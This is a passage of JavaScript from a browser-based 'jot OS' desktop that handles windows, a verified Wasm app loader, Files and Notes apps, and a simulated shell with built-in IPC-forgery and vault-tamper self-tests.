    const win = windows.get(winId), stage = $('os-stage');
    if (!win || !stage) return;
    if (!win.maximized) {
      win.prevRect = { x: win.x, y: win.y, w: win.w, h: win.h };
      win.maximized = true;
      win.x = 6; win.y = 6;
      win.w = Math.max(400, stage.clientWidth - 12);
      win.h = Math.max(300, stage.clientHeight - 12);
    } else if (win.prevRect) {
      Object.assign(win, win.prevRect);
      win.maximized = false;
    }
    win.el.style.left = win.x + 'px'; win.el.style.top = win.y + 'px';
    win.el.style.width = win.w + 'px'; win.el.style.height = win.h + 'px';
  }

  function closeWindow(winId) {
    const win = windows.get(winId);
    if (!win) return;
    if (win.kind === 'wasm' && win.slotIdx >= 0) closeSlot(win.slotIdx);
    win.el.remove();
    windows.delete(winId);
    if (focusedWinId === winId) {
      const top = Array.from(windows.values()).filter(w => !w.minimized).sort((a, b) => b.z - a.z)[0];
      if (top) focusWindow(top.id);
    }
    renderRail();
    renderTaskStrip();
  }

  // ---- Verified Wasm App Slot Loader ---------------------------------------------------------------------------
  function registerAppInLibrary(entry) {
    if (!entry || !entry.id || !entry.source) return;
    appLibrary.set(entry.id, {
      id: entry.id, label: entry.label || entry.unit || entry.id,
      icon: entry.icon || '✦', unit: entry.unit || entry.id,
      source: entry.source, abiVer: entry.abiVer || 2,
      certDigest: entry.certDigest || '', wcet: entry.wcet || 0,
      builtin: !!entry.builtin, bgAudio: !!entry.bgAudio,
    });
    renderRail();
    renderMonitorWindow();
  }

  async function fetchBuiltinSource(id) {
    if (builtinSourceCache.has(id)) return builtinSourceCache.get(id);
    const meta = WASM_BUILTIN.find(a => a.id === id);
    if (!meta) throw new Error('unknown app ' + id);
    const r = await fetch(meta.path);
    if (!r.ok) throw new Error(meta.path + ': HTTP ' + r.status);
    const src = await r.text();
    builtinSourceCache.set(id, src);
    registerAppInLibrary({ id: meta.id, label: meta.label, icon: meta.icon, unit: 'app_os_' + meta.id, source: src, abiVer: 2, builtin: true, bgAudio: meta.bgAudio });
    return src;
  }

  function mountWasmWindow(slotIdx, layout = {}) {
    const s = slots[slotIdx];
    const winId = 'wasm-' + slotIdx;
    const meta = WASM_BUILTIN.find(a => a.id === s.appId);
    const win = createOrFocusWindow({
      id: winId, appId: s.appId, kind: 'wasm', slotIdx,
      title: s.label, icon: s.icon || (meta ? meta.icon : '✦'),
      w: layout.w || (meta ? meta.w : 344), h: layout.h || (meta ? meta.h : 404),
      x: layout.x, y: layout.y,
    });
    s.winId = winId;
    win.title = s.label;
    win.appId = s.appId;
    win.el.querySelector('.win-name').textContent = s.label;
    if (!win.bodyEl.querySelector('canvas')) {
      win.bodyEl.innerHTML =
        '<div class="wasm-win-wrap">' +
          '<canvas id="desk-cv-' + slotIdx + '" width="' + s.w + '" height="' + s.h + '"></canvas>' +
          '<div class="wasm-win-foot">' +
            '<span id="desk-win-meta-' + slotIdx + '" class="dim">running</span>' +
            '<div class="wasm-foot-btns">' +
              '<button type="button" class="ghost xs" data-act="restart" title="Restart app from initial state">↺ Restart</button>' +
              '<button type="button" class="ghost xs" data-act="pause">Pause</button>' +
              '<button type="button" class="xs" data-act="opt" title="Ask connected AI to optimize this running app">⚡ Tune</button>' +
            '</div>' +
          '</div>' +
        '</div>';
      const cv = win.bodyEl.querySelector('canvas');
      const track = ev => {
        const r = cv.getBoundingClientRect();
        s.mouse.x = Math.max(0, Math.min(s.w - 1, Math.floor((ev.clientX - r.left) * s.w / Math.max(1, r.width))));
        s.mouse.y = Math.max(0, Math.min(s.h - 1, Math.floor((ev.clientY - r.top) * s.h / Math.max(1, r.height))));
        s.mouse.down = (ev.buttons & 1) ? 1 : 0;
      };
      cv.onpointermove = track;
      cv.onpointerdown = ev => {
        focusWindow(winId); cv.setPointerCapture(ev.pointerId); track(ev);
        if (s.bgAudio && sys() && sys().getAudioState().muted) { sys().setMuted(false); renderVolumeUi(); }
      };
      cv.onpointerup = cv.onpointercancel = track;
      win.bodyEl.querySelector('[data-act="restart"]').onclick = () => restartSlot(slotIdx);
      win.bodyEl.querySelector('[data-act="pause"]').onclick = () => togglePauseSlot(slotIdx);
      win.bodyEl.querySelector('[data-act="opt"]').onclick = () => optimizeSlotWithAi(slotIdx);
    }
    const cv = $('desk-cv-' + slotIdx);
    if (cv) {
      if (cv.width !== s.w || cv.height !== s.h) { cv.width = s.w; cv.height = s.h; }
      cv.classList.toggle('hd-canvas', s.abiVer >= 3);
      s.ctx = cv.getContext('2d');
      s.img = s.ctx.createImageData(s.w, s.h);
    }
    return win;
  }

  async function loadSourceIntoSlot(slotIdx, source, meta = {}, preserveState = false, layout = {}) {
    const slot = slots[slotIdx];
    if (!slot || !askFn || !dk) return { ok: false, reason: 'desktop not initialized' };
    slot.loading = true;
    try {
      const built = await askFn('build', { source }, 60000);
      if (!built.verify.ok) return { ok: false, gate: 1, reason: built.verify.reason, diagnostics: built.diagnostics };
      if (!built.compile.ok || !built.wasm) return { ok: false, gate: 2, reason: built.compile.reason, diagnostics: built.diagnostics };
      const adm = await askFn('admit', { bytes: built.wasm, wcet: 0 }, 60000);
      if (!adm.cert || !adm.cert.ok) return { ok: false, gate: 3, reason: adm.cert ? adm.cert.reason : 'cert failed', diagnostics: adm.cert ? adm.cert.diagnostics : [] };
      if (!adm.abi || !adm.abi.ok || !adm.module) {
        const msg = adm.abi ? adm.abi.reason : 'ABI check failed';
        return { ok: false, gate: 4, reason: msg, diagnostics: [{ code: 'app.abi', line: 0, message: msg, counterexample: '' }] };
      }

      const prevState = preserveState && slot.stU8 ? slot.stU8.slice() : null;
      const inst = new WebAssembly.Instance(adm.module);
      const x = inst.exports;
      const isV2 = !!x['region.Audio'];
      const fbb = Number(x['region.Fb.bytes'] && x['region.Fb.bytes'].value) || 0;
      const isV3 = isV2 && fbb === 640 * 360 * 4;
      const abiVer = isV3 ? 3 : (isV2 ? 2 : 1);
      const w = isV3 ? 640 : (isV2 ? 256 : 128);
      const h = isV3 ? 360 : (isV2 ? 256 : 128);
      const fbPtr = Number(x['region.Fb'].value), stPtr = Number(x['region.State'].value);
      const auPtr = isV2 ? Number(x['region.Audio'].value) : 0;
      const stU8 = new Uint8Array(x.memory.buffer, stPtr, 65536);
      if (prevState && prevState.length === 65536) stU8.set(prevState);

      slot.mod = adm.module; slot.inst = inst; slot.fn = x.jot_entry;
      slot.abiVer = abiVer; slot.w = w; slot.h = h;
      slot.fbPtr = fbPtr; slot.stPtr = stPtr; slot.auPtr = auPtr;
      slot.fbU8 = new Uint8Array(x.memory.buffer, fbPtr, w * h * 4);
      slot.stU8 = stU8;
      slot.auI32 = isV2 ? new Int32Array(x.memory.buffer, auPtr, 1024) : null;
      slot.source = source;
      slot.unit = (adm.cert && adm.cert.json && adm.cert.json.unit) || meta.unit || 'app';
      slot.label = meta.label || slot.unit;
      slot.icon = meta.icon || (slot.unit.includes('music') ? '♫' : '✦');
      slot.bgAudio = !!meta.bgAudio || slot.unit === 'app_os_music';
      slot.appId = meta.id || ('saved:' + slot.unit);
      slot.wcet = (adm.cert && adm.cert.json && Number(adm.cert.json.wcet_cycles)) || 0;
      slot.certDigest = (adm.cert && adm.cert.json && adm.cert.json.cert_digest) || '';
      slot.tick = preserveState ? slot.tick : 0n;
      slot.state = 1;

      mountWasmWindow(slotIdx, layout);
      const flags = 1 | ((slot.prio & 3) << 2) | ((slot.abiVer & 3) << 4) | (slotIdx === focusedSlot ? (1 << 6) : 0);
      dk.call(DCMD.SLOT_SET, slotIdx, flags, slot.budgetUs);

      if (!meta.builtin) {
        registerAppInLibrary({
          id: slot.appId, label: slot.label, icon: slot.icon, unit: slot.unit,
          source, abiVer: slot.abiVer, certDigest: slot.certDigest, wcet: slot.wcet,
          builtin: false, bgAudio: slot.bgAudio,
        });
      }
      renderMonitorWindow();
      renderRail();
      renderTaskStrip();
      return { ok: true, gate: 0, unit: slot.unit, abiVer: slot.abiVer, wcet: slot.wcet, certDigest: slot.certDigest };
    } finally {
      slot.loading = false;
    }
  }

  async function launchAppInSlot(slotIdx, appId, layout = {}) {
    if (!appId) { closeSlot(slotIdx); return { ok: true }; }
    const lib = appLibrary.get(appId);
    let src = lib ? lib.source : '';
    let meta = lib ? { ...lib } : WASM_BUILTIN.find(a => a.id === appId);
    if (!src) { src = await fetchBuiltinSource(appId); meta = appLibrary.get(appId); }
    notify('Verifying & launching ' + (meta.label || appId) + '…', 'active');
    const res = await loadSourceIntoSlot(slotIdx, src, meta, false, layout);
    if (res.ok) notify('🔒 ' + (meta.label || res.unit) + ' proven safe & running', 'ok');
    else notify('Blocked unsafe app: ' + res.reason, 'bad');
    return res;
  }

  function closeSlot(slotIdx) {
    const slot = slots[slotIdx];
    slot.state = 0; slot.mod = null; slot.inst = null; slot.fn = null;
    slot.appId = ''; slot.unit = ''; slot.label = 'Empty'; slot.icon = '◇'; slot.source = '';
    slot.execUs = 0; slot.wcet = 0; slot.certDigest = '';
    if (dk) dk.call(DCMD.SLOT_SET, slotIdx, 0 | ((slot.prio & 3) << 2), slot.budgetUs);
    const w = windows.get('wasm-' + slotIdx);
    if (w) { w.el.remove(); windows.delete(w.id); }
    renderMonitorWindow(); renderRail(); renderTaskStrip();
    if (lastVaultInfo.verified) saveVault(true).catch(() => {});
  }

  function restartSlot(slotIdx) {
    const s = slots[slotIdx];
    if (!s || s.state === 0) return;
    if (s.stU8) s.stU8.fill(0);
    s.tick = 0n;
    if (s.state === 2) togglePauseSlot(slotIdx);
    notify('↺ Restarted ' + s.label, 'ok');
  }

  function togglePauseSlot(slotIdx) {
    const s = slots[slotIdx];
    if (!s || s.state === 0) return;
    s.state = s.state === 1 ? 2 : 1;
    const flags = s.state | ((s.prio & 3) << 2) | ((s.abiVer & 3) << 4) | (slotIdx === focusedSlot ? (1 << 6) : 0);
    if (dk) dk.call(DCMD.SLOT_SET, slotIdx, flags, s.budgetUs);
    const w = windows.get('wasm-' + slotIdx);
    if (w) {
      w.el.classList.toggle('paused-win', s.state === 2);
      const b = w.bodyEl.querySelector('[data-act="pause"]');
      if (b) b.textContent = s.state === 2 ? 'Resume' : 'Pause';
    }
    renderMonitorWindow();
  }

  function focusSlot(slotIdx) {
    focusedSlot = Math.max(0, Math.min(3, slotIdx));
    const s = slots[focusedSlot];
    if (dk && s) dk.call(DCMD.SLOT_SET, focusedSlot, s.state | ((s.prio & 3) << 2) | ((s.abiVer & 3) << 4) | (1 << 6), s.budgetUs);
  }

  async function openApp(appId, opts = {}) {
    if (appId === 'browser') return openBrowserWindow(opts.url || 'jot://home');
    if (appId === 'files') return openFilesWindow();
    if (appId === 'notes') return openNotesWindow(opts.path);
    if (appId === 'terminal') return openTerminalWindow();
    if (appId === 'ai') return openAiHubWindow(opts.tab || 'chat');
    if (appId === 'packages') return openAiHubWindow('packages');
    if (appId === 'monitor') return openMonitorWindow();
    if (appId === 'devices') return openDevicesWindow();
    if (WASM_BUILTIN.some(a => a.id === appId)) installedPkgIds.add(appId);
    const already = slots.find(s => s.state > 0 && s.appId === appId);
    if (already) {
      const w = windows.get('wasm-' + already.idx);
      if (w) { w.minimized = false; w.el.hidden = false; focusWindow(w.id); return { ok: true, slot: already.idx }; }
    }
    const empty = slots.find(s => s.state === 0);
    return launchAppInSlot(empty ? empty.idx : 3, appId, opts);
  }

  // ---- 1. Files App (Right-click menu + Drag-and-Drop / Import / Download Local PC) ----------------------------
  function openFilesWindow() {
    const win = createOrFocusWindow({ id: 'files', appId: 'files', kind: 'native', title: 'Files', icon: '◫', w: 600, h: 420, x: 40, y: 24 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="app-toolbar">' +
          '<button type="button" class="ghost xs" id="fl-up">↑ Up</button>' +
          '<code id="fl-cwd" class="fl-cwd">/home/Documents</code>' +
          '<span class="spacer"></span>' +
          '<button type="button" class="xs" id="fl-new-txt">+ Note</button>' +
          '<button type="button" class="xs" id="fl-new-dir">+ Folder</button>' +
          '<button type="button" class="primary xs" id="fl-import">↓ Import from PC</button>' +
        '</div>' +
        '<div class="fl-split">' +
          '<aside class="fl-side" id="fl-dirs"></aside>' +
          '<div class="fl-list" id="fl-items"></div>' +
        '</div>' +
        '<div class="fl-foot dim">Tip: Right-click any file to Download/Rename/Delete, or drag files from your PC right onto this window.</div>';
      win.bodyEl.querySelector('#fl-up').onclick = () => {
        vfsCwd = normPath(vfsCwd + '/..', '/home') || '/home';
        if (vfsCwd === '/') vfsCwd = '/home';
        renderFilesWindow();
      };
      win.bodyEl.querySelector('#fl-new-txt').onclick = () => {
        const p = vfsWrite(vfsCwd + '/Note_' + (Object.keys(vfs).length + 1) + '.txt', '');
        openNotesWindow(p);
      };
      win.bodyEl.querySelector('#fl-new-dir').onclick = () => { vfsMkdir(vfsCwd + '/Folder_' + (vfsDirs().length + 1)); };
      win.bodyEl.querySelector('#fl-import').onclick = () => importLocalFilesToVfs(vfsCwd);
    }
    renderFilesWindow();
    return win;
  }

  function renderFilesWindow() {
    const dirsEl = $('fl-dirs'), itemsEl = $('fl-items'), cwdEl = $('fl-cwd');
    if (!dirsEl || !itemsEl) return;
    if (cwdEl) cwdEl.textContent = vfsCwd;
    dirsEl.replaceChildren(...vfsDirs().map(d => {
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'fl-dir-btn' + (d === vfsCwd ? ' on' : '');
      b.textContent = '◫ ' + d.replace(/^\/home\/?/, 'home/');
      b.onclick = () => { vfsCwd = d; renderFilesWindow(); };
      return b;
    }));
    const listed = vfsList(vfsCwd);
    const rows = [];
    for (const d of listed.dirs) {
      const row = document.createElement('div');
      row.className = 'fl-row';
      row.innerHTML = '<span>◫ <b>' + d + '</b></span><span class="dim">folder</span>';
      row.onclick = () => { vfsCwd = normPath(vfsCwd + '/' + d, '/home'); renderFilesWindow(); };
      rows.push(row);
    }
    for (const f of listed.files) {
      const row = document.createElement('div');
      row.className = 'fl-row';
      row.innerHTML = '<span>▤ <b>' + f.name + '</b></span><span class="dim">' + f.bytes + ' B</span>';
      row.onclick = () => openNotesWindow(f.path);
      row.oncontextmenu = ev => {
        ev.preventDefault(); ev.stopPropagation();
        showContextMenu(ev.clientX, ev.clientY, [
          { icon: '▤', label: 'Open in Notes', action: () => openNotesWindow(f.path) },
          { icon: '↑', label: 'Download to Local PC', action: () => { if (sys()) sys().downloadLocalFile(f.name, vfsRead(f.path) || ''); notify('Downloaded ' + f.name, 'ok'); } },
          { icon: '⧉', label: 'Duplicate', action: () => { vfsWrite(normPath('copy_' + f.name, vfsCwd), vfsRead(f.path) || ''); saveVault(true); } },
          { icon: '✎', label: 'Copy to Local Clipboard', action: async () => { if (sys()) { const ok = await sys().copyToLocalClipboard(vfsRead(f.path) || ''); notify(ok ? 'Copied to PC clipboard' : 'Clipboard unavailable', ok ? 'ok' : ''); } } },
          { sep: true },
          { icon: '×', label: 'Delete', danger: true, action: () => { vfsDelete(f.path); saveVault(true); } },
        ]);
      };
      rows.push(row);
    }
    if (!rows.length) {
      const empty = document.createElement('p');
      empty.className = 'dim'; empty.style.padding = '12px';
      empty.textContent = 'Empty folder. Right-click or drop files from your PC here.';
      rows.push(empty);
    }
    itemsEl.replaceChildren(...rows);
  }

  // ---- 2. Notes App (with Local Clipboard Sync & Download to PC) -----------------------------------------------
  function openNotesWindow(path) {
    if (path) activeNotePath = path;
    const win = createOrFocusWindow({ id: 'notes', appId: 'notes', kind: 'native', title: 'Notes', icon: '▤', w: 540, h: 400, x: 90, y: 50 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="app-toolbar">' +
          '<select id="nt-file" class="os-sel"></select>' +
          '<button type="button" class="primary xs" id="nt-save">Save</button>' +
          '<button type="button" class="ghost xs" id="nt-copy" title="Copy to Local PC Clipboard">Copy</button>' +
          '<button type="button" class="ghost xs" id="nt-paste" title="Paste from Local PC Clipboard">Paste</button>' +
          '<button type="button" class="ghost xs" id="nt-dl" title="Download file to Local PC">Export</button>' +
          '<span id="nt-meta" class="dim xs-note"></span>' +
        '</div>' +
        '<textarea id="nt-text" class="nt-area" spellcheck="false"></textarea>';
      win.bodyEl.querySelector('#nt-file').onchange = e => {
        activeNotePath = e.target.value;
        const txt = vfsRead(activeNotePath) || '';
        $('nt-text').value = txt;
        $('nt-meta').textContent = txt.length + ' chars';
      };
      const doSave = async () => {
        vfsWrite(activeNotePath, $('nt-text').value);
        const r = await saveVault(true);
        $('nt-meta').textContent = r.ok ? 'Saved (Vault)' : 'Saved';
        notify('Saved ' + activeNotePath, 'ok');
      };
      win.bodyEl.querySelector('#nt-save').onclick = doSave;
      win.bodyEl.querySelector('#nt-copy').onclick = async () => {
        const ok = sys() && await sys().copyToLocalClipboard($('nt-text').value);
        notify(ok ? 'Copied to local PC clipboard' : 'Clipboard access blocked', ok ? 'ok' : '');
      };
      win.bodyEl.querySelector('#nt-paste').onclick = async () => {
        const txt = sys() && await sys().readFromLocalClipboard();
        if (txt !== null) { $('nt-text').value += txt; notify('Pasted from local PC clipboard', 'ok'); }
        else notify('Clipboard read denied by browser', '');
      };
      win.bodyEl.querySelector('#nt-dl').onclick = () => {
        const base = activeNotePath.split('/').pop() || 'note.txt';
        if (sys()) sys().downloadLocalFile(base, $('nt-text').value);
        notify('Exported ' + base + ' to local PC', 'ok');
      };
      win.bodyEl.querySelector('#nt-text').onkeydown = e => {
        if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 's') { e.preventDefault(); doSave(); }
      };
    }
    const sel = $('nt-file');
    const docs = Object.keys(vfs).sort();
    if (sel) {
      sel.replaceChildren(...docs.map(p => Object.assign(document.createElement('option'), { value: p, textContent: p })));
      if (!docs.includes(activeNotePath) && docs.length) activeNotePath = docs[0];
      sel.value = activeNotePath;
    }
    if ($('nt-text')) {
      const txt = vfsRead(activeNotePath) || '';
      $('nt-text').value = txt;
      if ($('nt-meta')) $('nt-meta').textContent = txt.length + ' chars';
    }
    return win;
  }

  // ---- 3. Rich Interactive Terminal (30+ Commands, History, Tab Autocomplete, > Redir, | grep) -----------------
  const TERM_CMDS = [
    'help', 'ls', 'cd', 'pwd', 'cat', 'head', 'tail', 'grep', 'wc', 'cp', 'mv', 'mkdir', 'touch', 'rm',
    'tree', 'find', 'echo', 'ps', 'top', 'kill', 'open', 'run', 'close', 'browser', 'pkg', 'vol', 'theme', 'arrange',
    'ai', 'devices', 'hw', 'local', 'ipc', 'vault', 'neofetch', 'uname', 'date', 'uptime', 'history', 'clear',
  ];

  async function execSingleTermCmd(cmdLine) {
    const parts = cmdLine.match(/(?:[^\s"]+|"[^"]*")+/g) || [];
    const cmd = (parts[0] || '').toLowerCase();
    const args = parts.slice(1).map(a => a.replace(/^"|"$/g, ''));

    if (cmd === 'help') {
      return [
        'jot OS Shell — 30+ commands (Up/Down history, Tab complete, > redir, | grep):',
        '  Files:   ls [-l]  cd  pwd  cat  head  tail  grep  wc  cp  mv  mkdir  touch  rm  tree  find  echo',
        '  Apps:    ps  top  kill <slot>  open <app>  close <id>  arrange [grid|cascade]',
        '  System:  vol [0-100|mute|unmute]  theme [obsidian|ember|slate|deepsea]  uptime  date  uname  neofetch',
        '  AI/HW:   ai [scan|status|ask "<msg>"]   devices / hw   local',
        '  Shield:  ipc [status|grant|revoke|forge]   vault [status|save|verify|tamper]   history   clear',
      ].join('\n');
    }
    if (cmd === 'pwd') return termCwd;
    if (cmd === 'echo') return args.join(' ');
    if (cmd === 'date') return new Date().toLocaleString();
    if (cmd === 'uname') return 'jot-os 4.15C wasm32-microkernel (zero-LLVM, zero-trust)';
    if (cmd === 'uptime') {
      const s = Math.floor((Date.now() - bootTimeMs) / 1000);
      return 'up ' + Math.floor(s / 60) + 'm ' + (s % 60) + 's · ' + dk.num(DW.activeSlots) + ' active tasks · ' + deskFps + ' FPS (' + deskDropped + ' dropped)';
    }
    if (cmd === 'history') return termHistory.map((h, i) => String(i + 1).padStart(3) + '  ' + h).join('\n') || '(empty)';
    if (cmd === 'ls') {
      const longFmt = args.includes('-l');
      const target = args.find(a => !a.startsWith('-'));
      const l = vfsList(target ? normPath(target, termCwd) : termCwd);
      const out = [];
      for (const d of l.dirs) out.push(longFmt ? 'drwxr-xr-x       -  ' + d + '/' : d + '/');
      for (const f of l.files) out.push(longFmt ? '-rw-r--r--  ' + String(f.bytes).padStart(6) + '  ' + f.name : f.name);
      return out.join('\n') || '(empty)';
    }
    if (cmd === 'cd') {
      const t = normPath(args[0] || '/home', termCwd);
      termCwd = t === '/' ? '/home' : t;
      return termCwd;
    }
    if (cmd === 'mkdir') { if (!args[0]) return 'usage: mkdir <dir>'; return 'created ' + vfsMkdir(normPath(args[0], termCwd)); }
    if (cmd === 'touch') { if (!args[0]) return 'usage: touch <file>'; return 'created ' + vfsWrite(normPath(args[0], termCwd), vfsRead(normPath(args[0], termCwd)) || ''); }
    if (cmd === 'rm') { if (!args[0]) return 'usage: rm <file>'; return vfsDelete(normPath(args[0], termCwd)) ? 'removed ' + args[0] : 'rm: not found: ' + args[0]; }
    if (cmd === 'cp') {
      if (args.length < 2) return 'usage: cp <src> <dst>';
      const d = vfsRead(normPath(args[0], termCwd));
      if (d === null) return 'cp: not found: ' + args[0];
      return 'copied -> ' + vfsWrite(normPath(args[1], termCwd), d);
    }
    if (cmd === 'mv') {
      if (args.length < 2) return 'usage: mv <src> <dst>';
      const sp = normPath(args[0], termCwd), d = vfsRead(sp);
      if (d === null) return 'mv: not found: ' + args[0];
      const dp = vfsWrite(normPath(args[1], termCwd), d);
      vfsDelete(sp);
      return 'moved -> ' + dp;
    }
    if (cmd === 'cat') {
      if (!args[0]) return 'usage: cat <file>';
      const t = vfsRead(normPath(args[0], termCwd));
      return t === null ? 'cat: not found: ' + args[0] : t;
    }
    if (cmd === 'head' || cmd === 'tail') {
      if (!args[0]) return 'usage: ' + cmd + ' <file> [lines]';
      const t = vfsRead(normPath(args[0], termCwd));
      if (t === null) return cmd + ': not found: ' + args[0];
      const n = Math.max(1, Number(args[1]) || 8);
      const lines = t.split('\n');
      return (cmd === 'head' ? lines.slice(0, n) : lines.slice(-n)).join('\n');
    }
    if (cmd === 'wc') {
      if (!args[0]) return 'usage: wc <file>';
      const t = vfsRead(normPath(args[0], termCwd));
      if (t === null) return 'wc: not found: ' + args[0];
      const lines = t ? t.split('\n').length : 0;
      const words = t.trim() ? t.trim().split(/\s+/).length : 0;
      return lines + ' lines, ' + words + ' words, ' + t.length + ' bytes  ' + args[0];
    }
    if (cmd === 'grep') {
      if (args.length < 2) return 'usage: grep <pattern> <file>';
      const pat = args[0].toLowerCase(), t = vfsRead(normPath(args[1], termCwd));
      if (t === null) return 'grep: not found: ' + args[1];
      return t.split('\n').filter(l => l.toLowerCase().includes(pat)).join('\n') || '(no matches)';
    }
    if (cmd === 'tree') {
      const dirs = vfsDirs(), files = Object.keys(vfs).sort();
      return ['📁 Directories:', ...dirs.map(d => '  ' + d + '/'), '📄 Files:', ...files.map(f => '  ' + f + ' (' + vfs[f].length + ' B)')].join('\n');
    }
    if (cmd === 'find') {
      const q = (args[0] || '').toLowerCase();
      return Object.keys(vfs).filter(k => k.toLowerCase().includes(q)).sort().join('\n') || '(none)';
    }
    if (cmd === 'ps' || cmd === 'top') {
      const hdr = 'SLOT  STATE    PRIO  EXEC_US  FPS   APP';
      const rows = slots.map(s =>
        '  ' + s.idx + '   ' + (s.state === 1 ? 'RUN     ' : s.state === 2 ? 'PAUSE   ' : 'IDLE    ') +
        ' P' + s.prio + '   ' + String(s.execUs).padStart(5) + '    ' + String(deskFps).padStart(3) + '   ' + (s.label || '-')
      );
      const summary = cmd === 'top'
        ? '\nTotal exec: ' + dk.num(DW.totalExecUs) + ' us | Switches: ' + dk.num(DW.switches) + ' | PMM: ' + dk.num(DW.pmmInUse) + '/64 | Dropped: ' + deskDropped
        : '';
      return [hdr, ...rows].join('\n') + summary;
    }
    if (cmd === 'kill') {
      const sl = Number(args[0]);
      if (isNaN(sl) || sl < 0 || sl > 3) return 'usage: kill <0..3>';
      closeSlot(sl);
      return 'stopped slot #' + sl;
    }
    if (cmd === 'browser') {
      const target = args.join(' ') || 'jot://home';
      openBrowserWindow(target);
      return 'opened jot Browser -> ' + target;
    }
    if (cmd === 'open' || cmd === 'run') {
      if (!args[0]) return 'usage: open <browser|files|notes|terminal|ai|monitor|devices|music|starfighter|breakout|synth|calc>';
      await openApp(args[0]);
      return 'opened ' + args[0];
    }
    if (cmd === 'close') {
      if (!args[0]) return 'usage: close <winId>';
      closeWindow(args[0]);
      return 'closed ' + args[0];
    }
    if (cmd === 'pkg') {
      const sub = (args[0] || 'list').toLowerCase();
      if (sub === 'install' && args[1]) { await installPackage(args[1], false); return 'installed ' + args[1]; }
      if (sub === 'remove' && args[1]) { uninstallPackage(args[1]); return 'removed ' + args[1]; }
      const inst = Array.from(installedPkgIds);
      for (const a of appLibrary.values()) if (!a.builtin) inst.push(a.id);
      const avail = WASM_BUILTIN.filter(b => !installedPkgIds.has(b.id)).map(b => b.id);
      return 'Installed: ' + (inst.join(', ') || '(none)') + '\nAvailable: ' + (avail.join(', ') || '(all installed)');
    }
    if (cmd === 'vol') {
      if (!sys()) return 'audio unavailable';
      if (!args[0]) { const a = sys().getAudioState(); return 'volume=' + a.volume + '% muted=' + a.muted + ' (' + a.sampleRate + ' Hz)'; }
      if (args[0] === 'mute') { sys().setMuted(true); renderVolumeUi(); return 'muted'; }
      if (args[0] === 'unmute') { sys().setMuted(false); renderVolumeUi(); return 'unmuted'; }
      const st = sys().setVolume(Number(args[0]));
      renderVolumeUi();
      return 'volume=' + st.volume + '% muted=' + st.muted;
    }
    if (cmd === 'theme') {
      if (!args[0]) return 'theme=' + currentTheme + ' (available: ' + THEMES.join(', ') + ')';
      return 'theme -> ' + setTheme(args[0]);
    }
    if (cmd === 'arrange') {
      const m = args[0] === 'cascade' ? 'cascade' : 'grid';
      arrangeWindows(m);
      return 'arranged windows (' + m + ')';
    }
    if (cmd === 'ai') {
      const sub = (args[0] || 'status').toLowerCase();
      if (sub === 'scan' || sub === 'status') {
        await refreshAiDiscovery();
        const lines = lastAiScan.discovered.map(d => (d.available ? '[OK] ' : '[--] ') + d.name.padEnd(24) + ' (' + d.cost + ') — ' + d.note);
        return 'Active AI: ' + (activeAiChoice.model || 'none') + '\n' + lines.join('\n');
      }
      if (sub === 'ask') {
        const q = args.slice(1).join(' ');
        if (!q) return 'usage: ai ask "<question>"';
        return await askAiChat(q);
      }
      return 'usage: ai [scan|status|ask "<prompt>"]';
    }
    if (cmd === 'devices' || cmd === 'hw') {
      const hw = await refreshDevices();
      return [
        'CPU:     ' + hw.cpu.cores + ' cores · ' + (hw.cpu.memoryGB ? hw.cpu.memoryGB + ' GB RAM · ' : '') + 'Wasm SIMD=' + hw.cpu.wasmSimd,
        'GPU:     ' + hw.display.gpu.api + ' · ' + hw.display.gpu.renderer,
        'Display: ' + hw.display.viewport + ' (screen ' + hw.display.screen + ', DPR ' + hw.display.dpr + ', ' + hw.display.fps + ' FPS)',
        'Audio:   ' + hw.audio.sampleRate + ' Hz · vol=' + hw.audio.volume + '% · muted=' + hw.audio.muted,
        'Input:   Keyboard + Pointer' + (hw.input.touch ? ' + Touch' : '') + ' · Gamepads=' + hw.input.gamepads.length,
        'Local:   ' + (hw.localLink.bridgeConnected ? 'Bridge ONLINE (' + hw.localLink.bridgePingMs + ' ms, ' + hw.localLink.bridgeModels.length + ' AIs)' : 'Bridge offline') + ' · Clipboard=' + hw.localLink.clipboardApi,
      ].join('\n');
    }
    if (cmd === 'local') {
      const hw = await refreshDevices();
      return 'Host: ' + hw.localLink.hostOrigin + ' | Bridge: ' + (hw.localLink.bridgeConnected ? 'CONNECTED (' + hw.localLink.bridgePingMs + ' ms)' : 'OFFLINE') +
        ' | Storage: ' + hw.localLink.storage.usageMB + '/' + hw.localLink.storage.quotaMB + ' MB | Clipboard: ' + hw.localLink.clipboardApi;
    }
    if (cmd === 'ipc') {
      const sub = (args[0] || 'status').toLowerCase();
      if (sub === 'grant') return 'granted ep0 token=' + grantIpcRoute(0, Number(args[1] || 0), Number(args[2] || 1));
      if (sub === 'revoke') return 'revoked ep0 (' + revokeIpcRoute(0) + ' tokens)';
      if (sub === 'forge') { const f = testForgedIpc(0); return 'forge refused=' + f.refused + ' total_refused=' + f.refusedCount + ' pmm_in_use=' + f.pmmInUse; }
      return 'IPC delivered=' + dk.num(DW.ipcDelivered) + ' refused=' + dk.num(DW.ipcRefused) + ' pmm_in_use=' + dk.num(DW.pmmInUse);
    }
    if (cmd === 'vault') {
      const sub = (args[0] || 'status').toLowerCase();
      if (sub === 'save') { const r = await saveVault(false); return r.ok ? 'SEALED sha256=' + r.sha256 : 'FAIL'; }
      if (sub === 'verify') { const r = await restoreVault(false); return r.ok ? 'VERIFIED sha256=' + r.sha256 : 'FAIL'; }
      if (sub === 'tamper') { const r = await tamperVaultAudit(); return 'tamper_rejected=' + r.rejected + ' bad=' + r.vaultBad; }
      return 'vault verified=' + lastVaultInfo.verified + ' sha256=' + (lastVaultInfo.sha256 || 'unsaved');
    }
    if (cmd === 'neofetch') {
      const hw = lastHwProbe || await refreshDevices();
      return [
        '  ╔═══╗  jot OS 4.15C (Autonomous Verified Desktop)',
        '  ║ ◈ ║  Theme:    ' + currentTheme + '  |  FPS: ' + deskFps + ' (' + deskDropped + ' dropped)',
        '  ╚═══╝  Kernel:   Wasm Microkernel (' + (dk ? dk.word(DW.digest).toString(16).padStart(16, '0') : '-') + ')',
        '         GPU/CPU:  ' + hw.cpu.cores + ' cores · ' + hw.display.gpu.renderer.slice(0, 42),
        '         AI Link:  ' + (activeAiChoice.model || 'Offline (run scripts/run_os_demo.ps1)'),
